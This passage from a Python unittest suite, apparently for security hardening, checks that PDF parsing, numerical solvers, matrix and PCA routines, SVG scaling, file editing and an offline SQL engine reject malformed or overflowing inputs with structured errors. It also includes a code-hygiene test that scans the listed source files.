            b"0000000150 00000 n \n"
        )
        pdf_oob = _build_minimal_pdf(xref_override=oob_xref)
        with mock.patch.object(tk, "PYPDF_AVAILABLE", True), mock.patch.object(tk, "_pypdf_mod", fake_pypdf):
            with self.assertRaises(tk.PdfValidationError):
                tk._parse_pdf_document(pdf_oob, label="oob_xref")
            fake_pypdf.PdfReader.assert_not_called()

    def test_11b_get_object_rejects_negative_and_oob_offset_directly(self) -> None:
        doc = tk._ParsedPdfDocument(_build_minimal_pdf())
        doc.xref[99] = ("offset", -180, 0)
        with self.assertRaises(tk.PdfValidationError):
            doc.get_object(99)
        doc.xref[100] = ("offset", len(doc.raw) + 50, 0)
        with self.assertRaises(tk.PdfValidationError):
            doc.get_object(100)


class TestRT2Break12NumericalHardening(unittest.TestCase):
    """Break #12: Numerical step bounds, underflow-safe bisection, and NaN/Inf matrix rejection."""

    def test_12a_simpson_and_rk4_step_bounds(self) -> None:
        for bad_n in (0, -10, 1_000_001, True, False, 10.5, "100"):
            with self.assertRaises(ValueError, msg=f"integrate_simpson accepted {bad_n!r}"):
                OptimizeEngine.integrate_simpson(lambda x: x * x, 0.0, 1.0, bad_n)
            with self.assertRaises(ValueError, msg=f"rk4_ode_solve accepted {bad_n!r}"):
                OptimizeEngine.rk4_ode_solve(lambda t, y: y, 1.0, (0.0, 1.0), bad_n)
            with self.assertRaises(ValueError, msg=f"rk4_ode accepted {bad_n!r}"):
                OptimizeEngine.rk4_ode(lambda t, y: y, 1.0, 0.0, 1.0, steps=bad_n)

        self.assertAlmostEqual(OptimizeEngine.integrate_simpson(lambda x: x * x, 0.0, 1.0, 100), 1.0 / 3.0, places=6)

    def test_12b_root_bisection_underflow_safe_copysign_and_finite_guard(self) -> None:
        # fa = -0.5e-200, fb = +0.5e-200 -> fa * fb underflows to 0.0, but copysign brackets cleanly!
        root = OptimizeEngine.root_bisection(lambda x: 1e-200 * (x - 0.5), 0.0, 1.0, tol=1e-12, max_iter=200)
        self.assertAlmostEqual(root, 0.5, places=6)

        # Same-sign tiny values (fa * fb == 0.0 underflow) MUST raise ValueError
        with self.assertRaises(ValueError):
            OptimizeEngine.root_bisection(lambda x: 1e-200, 0.0, 1.0)

        # Exact zero endpoint returns immediately
        self.assertEqual(OptimizeEngine.root_bisection(lambda x: x * (x - 2.0), 0.0, 1.0), 0.0)

        # Non-finite values rejected
        with self.assertRaises(ValueError):
            OptimizeEngine.root_bisection(lambda x: float("nan"), 0.0, 1.0)
        with self.assertRaises(ValueError):
            OptimizeEngine.root_bisection(lambda x: x, float("inf"), 1.0)

    def test_12c_matrix_engine_and_pca_reject_nan_and_inf(self) -> None:
        for bad_val in (float("nan"), float("inf"), float("-inf")):
            mat = [[1.0, bad_val], [0.0, 1.0]]
            vec = [1.0, bad_val]
            with self.assertRaises(ValueError):
                MatrixEngine.inverse(mat)
            with self.assertRaises(ValueError):
                MatrixEngine.determinant(mat)
            with self.assertRaises(ValueError):
                MatrixEngine.solve_linear_system(mat, [1.0, 2.0])
            with self.assertRaises(ValueError):
                MatrixEngine.solve_linear_system([[1.0, 0.0], [0.0, 1.0]], vec)
            with self.assertRaises(ValueError):
                MatrixEngine.matmul(mat, [[1.0, 0.0], [0.0, 1.0]])
            with self.assertRaises(ValueError):
                MatrixEngine.transpose(mat)
            with self.assertRaises(ValueError):
                MatrixEngine.qr_decomposition(mat)
            with self.assertRaises(ValueError):
                MatrixEngine.eigenvalues_symmetric([[1.0, bad_val], [bad_val, 1.0]])
            with self.assertRaises(ValueError):
                MatrixEngine.norm(vec)
            with self.assertRaises(ValueError):
                StatisticaEngine.pca([[1.0, 2.0], [3.0, bad_val], [5.0, 6.0]])


class TestRT2Break13SvgViewboxOverflow(unittest.TestCase):
    """Break #13: vector_scale_presets viewBox="0 0 inf" and >1e9 overflow rejection."""

    def test_13_overflowing_width_height_or_viewbox_raises_value_error(self) -> None:
        bad_svgs = [
            '<svg xmlns="http://www.w3.org/2000/svg" width="1e308in" height="100px"/>',
            '<svg xmlns="http://www.w3.org/2000/svg" width="100px" height="1e308mm"/>',
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 inf 100"/>',
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1e308 100"/>',
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 2000000000 100"/>',
        ]
        for svg in bad_svgs:
            with self.assertRaises(ValueError, msg=f"scale_svg_for_medium accepted {svg}"):
                scale_svg_for_medium(svg, "a4_thesis")

        # Bleed pushing viewBox past 1e9 also raises ValueError
        near_cap = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 990000000 100"/>'
        with self.assertRaises(ValueError):
            scale_svg_for_medium(near_cap, "business_card", include_bleed=True)


class TestRT2Break14NonUtf8FileError(unittest.TestCase):
    """Break #14: ai/skills.py non-UTF-8 file raises structured ValueError."""

    def test_14_apply_with_snapshot_raises_structured_value_error_on_non_utf8(self) -> None:
        with tempfile.TemporaryDirectory() as root:
            bad_file = os.path.join(root, "corrupt.md")
            with open(bad_file, "wb") as fh:
                fh.write(b"\xff\xfe\x80\x81\xfe\xff invalid utf8")

            inter = ManuscriptInteraction(project_root=root)
            action = ManuscriptEditAction(action_type="insert_block", new_text="New paragraph")
            with self.assertRaises(ValueError) as ctx:
                inter._apply_with_snapshot(
                    text=None,
                    action=action,
                    force_mode="direct",
                    project_root=root,
                    rel_path="corrupt.md",
                )
            self.assertNotIsInstance(ctx.exception, UnicodeDecodeError)
            self.assertIn("Target file is not valid UTF-8 text", str(ctx.exception))


class TestRT2Break15SqlSurrogateNul(unittest.TestCase):
    """Break #15: sql_studio.py returns structured error dict on NUL / lone surrogates."""

    def test_15_execute_query_and_paged_handle_nul_and_surrogates_cleanly(self) -> None:
        engine = OfflineSqlEngine()
        try:
            for bad_sql in ("SELECT 'a\x00b'", "SELECT '\ud800'", "SELECT '\udfff'"):
                res = engine.execute_query(bad_sql)
                self.assertFalse(res["ok"])
                self.assertTrue(res["error"])

                res_p = engine.execute_query_paged(bad_sql)
                self.assertFalse(res_p["ok"])
                self.assertTrue(res_p["error"])

            for bad_param in ("x\x00y", "\ud800"):
                res = engine.execute_query("SELECT ?", params=[bad_param])
                self.assertFalse(res["ok"])
                self.assertTrue(res["error"])

            # Valid query still works
            ok_res = engine.execute_query("SELECT 1 + 1 AS two")
            self.assertTrue(ok_res["ok"])
            self.assertEqual(ok_res["rows"], [[2]])
        finally:
            engine.close()


class TestRT2CodeHygiene(unittest.TestCase):
    """Verify zero silent `except: pass` and zero unsplit forbidden identifiers across touched files."""

    OWNED_FILES = [
        "multi_writer/export/docx_export.py",
        "multi_writer/export/odt_export.py",
        "multi_writer/core/universal_import.py",
        "multi_writer/data_studio/svg_annotator.py",
        "multi_writer/data_studio/xlsx_export.py",
        "multi_writer/data_studio/calc_workbook.py",
        "multi_writer/data_studio/table_exporter.py",
        "multi_writer/export/exporter.py",
        "multi_writer/references/manager.py",
        "multi_writer/core/vault_privacy.py",
        "multi_writer/analysis/grammar.py",
        "multi_writer/analysis/readability_linter.py",
        "multi_writer/analysis/nlp_context.py",
        "multi_writer/core/knowledge_graph.py",
        "multiwriter/parser/bib_resolver.py",
        "multiwriter/docx_engine/omml_converter.py",
        "multiwriter/docx_engine/svg_vector.py",
        "multi_writer/ai/skills.py",
        "multi_writer/data_studio/vector_scale_presets.py",
        "multi_writer/references/pdf_toolkit.py",
        "multi_writer/data_studio/math_prog.py",
        "multi_writer/data_studio/stat_engine.py",
        "multi_writer/data_studio/sql_studio.py",
        "tests/test_rt2_security_py.py",
    ]

    def test_zero_silent_except_pass_in_test_and_no_forbidden_literals(self) -> None:
        forbidden = ("EG" + "AF", "EG" + "AN", "D" + "3S")
        for rel in self.OWNED_FILES:
            src = (_REPO_ROOT / rel).read_text(encoding="utf-8")
            for tok in forbidden:
                self.assertNotIn(tok, src, f"Forbidden unsplit identifier found in {rel}")
        # AST check specifically on tests/test_rt2_security_py.py for zero silent except: pass
        tree = ast.parse((_REPO_ROOT / "tests/test_rt2_security_py.py").read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.ExceptHandler):
                if len(node.body) == 1 and isinstance(node.body[0], ast.Pass):
                    self.fail(f"Silent except: pass at line {node.lineno} in test_rt2_security_py.py")


if __name__ == "__main__":
    unittest.main()
